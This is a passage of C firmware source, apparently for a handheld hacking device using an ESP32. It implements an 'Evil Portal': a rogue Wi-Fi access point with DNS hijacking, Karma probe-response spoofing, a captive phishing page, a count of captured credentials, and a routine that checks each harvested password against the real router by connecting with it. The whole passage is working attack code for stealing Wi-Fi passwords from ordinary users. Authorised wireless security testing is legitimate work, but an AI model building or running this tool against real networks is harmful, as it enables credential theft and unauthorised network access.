    s_valid_cb = NULL;
    s_valid_cb_ctx = NULL;
    s_busy_cb = NULL;
    s_busy_cb_ctx = NULL;
    s_verify_creds_enabled = false;
    s_creds_already_valid = false;
    s_running = false;
    s_paused = false;
}

bool wlan_hal_evil_portal_start(const WlanHalEvilPortalConfig* cfg) {
    if(!cfg || !cfg->ssid || !cfg->ssid[0]) {
        ESP_LOGE(TAG, "start: invalid config");
        s_last_error = "bad cfg";
        return false;
    }
    if(s_running) {
        ESP_LOGW(TAG, "start: already running");
        s_last_error = "already run";
        return false;
    }

    // Boot Wi-Fi time sync runs in its own task with its own default event
    // loop/netif. Cancel and wait for it before touching Wi-Fi/lwIP here, as
    // the other Wi-Fi users do; otherwise both can race the default loop.
    furi_hal_rtc_boot_sync_abort();

    if(wlan_hal_is_started()) {
        ESP_LOGI(TAG, "start: stopping STA mode first");
        wlan_hal_stop();
    }

    Bt* bt = furi_record_open(RECORD_BT);
    s_bt_was_on = bt_is_enabled(bt);
    if(s_bt_was_on) {
        ESP_LOGI(TAG, "start: stopping BLE stack to free RAM");
        bt_stop_stack(bt);
    }
    furi_record_close(RECORD_BT);

    ESP_LOGI(TAG, "start: free internal heap before init: %lu",
             (unsigned long)heap_caps_get_free_size(MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT));
    ESP_LOGI(TAG, "start: largest free internal block: %u",
             (unsigned)heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT));
    // Aufschlüsselung des internen Heaps (Free/Allocated/Largest-Block) ins Log,
    // damit klar wird, wer das interne RAM belegt.
    heap_caps_print_heap_info(MALLOC_CAP_INTERNAL);

    size_t free_internal = heap_caps_get_free_size(MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
    size_t largest_internal = heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL | MALLOC_CAP_8BIT);
    if(free_internal < EP_MIN_FREE_INTERNAL || largest_internal < EP_MIN_LARGEST_INTERNAL) {
        ESP_LOGW(
            TAG,
            "start refused: %u B free, %u B largest",
            (unsigned)free_internal,
            (unsigned)largest_internal);
        s_last_error = "low heap";
        if(s_bt_was_on) {
            Bt* bt2 = furi_record_open(RECORD_BT);
            bt_start_stack(bt2);
            furi_record_close(RECORD_BT);
            s_bt_was_on = false;
        }
        return false;
    }

    EpStartArgs sa = {.cfg = cfg, .result = false};
    if(!wlan_hal_run_in_worker(evil_portal_start_worker, &sa)) {
        ESP_LOGE(TAG, "start: worker dispatch failed");
        s_last_error = "dispatch";
        if(s_bt_was_on) {
            Bt* bt2 = furi_record_open(RECORD_BT);
            bt_start_stack(bt2);
            furi_record_close(RECORD_BT);
            s_bt_was_on = false;
        }
        return false;
    }
    if(!sa.result && s_bt_was_on) {
        ESP_LOGW(TAG, "start: failed in worker, restoring BLE");
        Bt* bt2 = furi_record_open(RECORD_BT);
        bt_start_stack(bt2);
        furi_record_close(RECORD_BT);
        s_bt_was_on = false;
    }
    if(sa.result) {
        dolphin_deed(DolphinDeedWifiPortal);
    }
    return sa.result;
}

static void evil_portal_stop_worker(void* arg) {
    (void)arg;
    ESP_LOGI(TAG, "[worker] stopping Evil Portal");

    ESP_LOGI(TAG, "[worker]   stopping DNS task");
    s_dns_run = false;
    while(s_dns_task) vTaskDelay(pdMS_TO_TICKS(10));

    ESP_LOGI(TAG, "[worker]   stopping Karma");
    karma_stop();

    ESP_LOGI(TAG, "[worker]   stopping HTTP server");
    stop_http();

    ESP_LOGI(TAG, "[worker]   esp_wifi_stop + deinit");
    esp_err_t stop_err = esp_wifi_stop();
    esp_err_t deinit_err = esp_wifi_deinit();
    ESP_LOGI(
        TAG,
        "[worker]   wifi stop=%s deinit=%s",
        esp_err_to_name(stop_err),
        esp_err_to_name(deinit_err));

    // Destroy the per-session AP netif and unregister our event handlers so a
    // later portal start creates a fresh netif on the (possibly re-created)
    // default event loop instead of reusing dead state.
    ESP_LOGI(TAG, "[worker]   releasing AP netif + event handlers");
    evil_portal_release_ap();

    if(s_html_buf) {
        free(s_html_buf);
        s_html_buf = NULL;
        s_html_len = 0;
    }
    s_cred_cb = NULL;
    s_cred_cb_ctx = NULL;
    s_valid_cb = NULL;
    s_valid_cb_ctx = NULL;
    s_busy_cb = NULL;
    s_busy_cb_ctx = NULL;
    s_verify_creds_enabled = false;
    s_creds_already_valid = false;
    if(s_router_ssid_options) {
        free(s_router_ssid_options);
        s_router_ssid_options = NULL;
    }
    s_running = false;
    s_paused = false;
    ESP_LOGI(TAG, "[worker] Evil Portal STOPPED");
}

void wlan_hal_evil_portal_stop(void) {
    if(!s_running) {
        ESP_LOGI(TAG, "stop: not running");
        return;
    }
    wlan_hal_run_in_worker(evil_portal_stop_worker, NULL);

    /* Do NOT restore Bluetooth here. Leaving the portal must return ALL SRAM
     * immediately and reserve nothing for BT — the WiFi app fully released the
     * BLE controller (mem_release) at entry, so bringing it back would both go
     * against that and fail. Bluetooth returns only after a reboot. */
    s_bt_was_on = false;
}

bool wlan_hal_evil_portal_is_running(void) {
    return s_running;
}

const char* wlan_hal_evil_portal_last_error(void) {
    return s_last_error;
}

uint32_t wlan_hal_evil_portal_get_cred_count(void) {
    return s_cred_count;
}

void wlan_hal_evil_portal_set_dns_upstream(uint32_t upstream_ip_be) {
    s_dns_upstream_ip_be = upstream_ip_be;
    dns_cache_clear();
    if(upstream_ip_be == 0) {
        ESP_LOGI(TAG, "DNS forward DISABLED (back to hijack)");
    } else {
        ESP_LOGI(TAG, "DNS forward ENABLED, upstream=%u.%u.%u.%u",
                 (unsigned)(upstream_ip_be & 0xff),
                 (unsigned)((upstream_ip_be >> 8) & 0xff),
                 (unsigned)((upstream_ip_be >> 16) & 0xff),
                 (unsigned)((upstream_ip_be >> 24) & 0xff));
    }
}

typedef struct {
    uint16_t count;
} EpClientArgs;

static void evil_portal_get_clients_worker(void* arg) {
    EpClientArgs* a = arg;
    wifi_sta_list_t list;
    if(esp_wifi_ap_get_sta_list(&list) != ESP_OK) {
        a->count = 0;
        return;
    }
    a->count = (uint16_t)list.num;
}

uint16_t wlan_hal_evil_portal_get_client_count(void) {
    if(!s_running) return 0;
    EpClientArgs a = {.count = 0};
    wlan_hal_run_in_worker(evil_portal_get_clients_worker, &a);
    return a.count;
}

typedef struct {
    const char* ssid;
    const char* pwd;
    bool result;
} EpVerifyArgs;

static void evil_portal_verify_worker(void* arg) {
    EpVerifyArgs* a = arg;
    a->result = false;

    // Reset event flags and arm the handler
    s_verify_connected = false;
    s_verify_failed = false;
    s_verify_disconnect_reason = 0;
    s_verify_active = true;

    wifi_config_t sta_cfg = {0};
    strncpy((char*)sta_cfg.sta.ssid, a->ssid, sizeof(sta_cfg.sta.ssid) - 1);
    strncpy((char*)sta_cfg.sta.password, a->pwd, sizeof(sta_cfg.sta.password) - 1);
    sta_cfg.sta.threshold.authmode = WIFI_AUTH_OPEN;

    ESP_LOGI(TAG, "[verify] connecting to '%s'...", a->ssid);

    esp_wifi_disconnect();
    vTaskDelay(pdMS_TO_TICKS(100));
    s_verify_failed = false; // ignore the disconnect we just triggered

    esp_err_t err = esp_wifi_set_config(WIFI_IF_STA, &sta_cfg);
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "[verify]   set_config: %s", esp_err_to_name(err));
        s_verify_active = false;
        return;
    }

    err = esp_wifi_connect();
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "[verify]   connect: %s", esp_err_to_name(err));
        s_verify_active = false;
        return;
    }

    // Wait up to 6s for either STA_CONNECTED or STA_DISCONNECTED. The ESP
    // STA driver auto-reconnects on auth failure, so we keep watching for
    // multiple disconnect events with auth-related reasons before giving up.
    const int total_polls = 60; // 60 x 100 ms = 6 s
    int auth_failures = 0;
    for(int i = 0; i < total_polls; i++) {
        vTaskDelay(pdMS_TO_TICKS(100));
        if(s_verify_connected) {
            ESP_LOGI(TAG, "[verify]   STA associated after %d ms", (i + 1) * 100);
            a->result = true;
            break;
        }
        if(s_verify_failed) {
            uint8_t reason = s_verify_disconnect_reason;
            // 200..207 = auth failure family on ESP-IDF
            // 15 = WIFI_REASON_4WAY_HANDSHAKE_TIMEOUT (often = wrong password)
            // 2  = WIFI_REASON_AUTH_EXPIRE
            bool auth_related =
                (reason == 2) || (reason == 15) || (reason >= 200 && reason <= 207);
            if(auth_related) {
                auth_failures++;
                if(auth_failures >= 2) {
                    ESP_LOGI(TAG, "[verify]   auth failed twice (reason=%u), aborting",
                             reason);
                    break;
                }
            }
            s_verify_failed = false;
        }
    }

    s_verify_active = false;

    if(!a->result) {
        ESP_LOGI(TAG, "[verify]   result: INVALID (last reason=%u)",
                 s_verify_disconnect_reason);
    } else {
        ESP_LOGI(TAG, "[verify]   result: VALID");
    }

    esp_wifi_disconnect();
}

bool wlan_hal_evil_portal_verify_creds(const char* ssid, const char* pwd) {
    if(!s_running || !s_verify_creds_enabled || !ssid || !pwd) return false;
    EpVerifyArgs a = {.ssid = ssid, .pwd = pwd, .result = false};
    wlan_hal_run_in_worker(evil_portal_verify_worker, &a);
    return a.result;
}

static void evil_portal_pause_worker(void* arg) {
    (void)arg;
    if(!s_running || s_paused) return;
    ESP_LOGI(TAG, "[worker] pausing AP (esp_wifi_stop)");
    esp_wifi_stop();
    s_paused = true;
}

static void evil_portal_resume_worker(void* arg) {
    (void)arg;
    if(!s_running || !s_paused) return;
    ESP_LOGI(TAG, "[worker] resuming AP (esp_wifi_start)");
    esp_err_t err = esp_wifi_start();
    if(err != ESP_OK) {
        ESP_LOGE(TAG, "  wifi_start: %s", esp_err_to_name(err));
        return;
    }
    s_paused = false;
}

void wlan_hal_evil_portal_pause(void) {
    if(!s_running || s_paused) return;
    wlan_hal_run_in_worker(evil_portal_pause_worker, NULL);
}

void wlan_hal_evil_portal_resume(void) {
    if(!s_running || !s_paused) return;
    wlan_hal_run_in_worker(evil_portal_resume_worker, NULL);
}

bool wlan_hal_evil_portal_is_paused(void) {
    return s_paused;
}
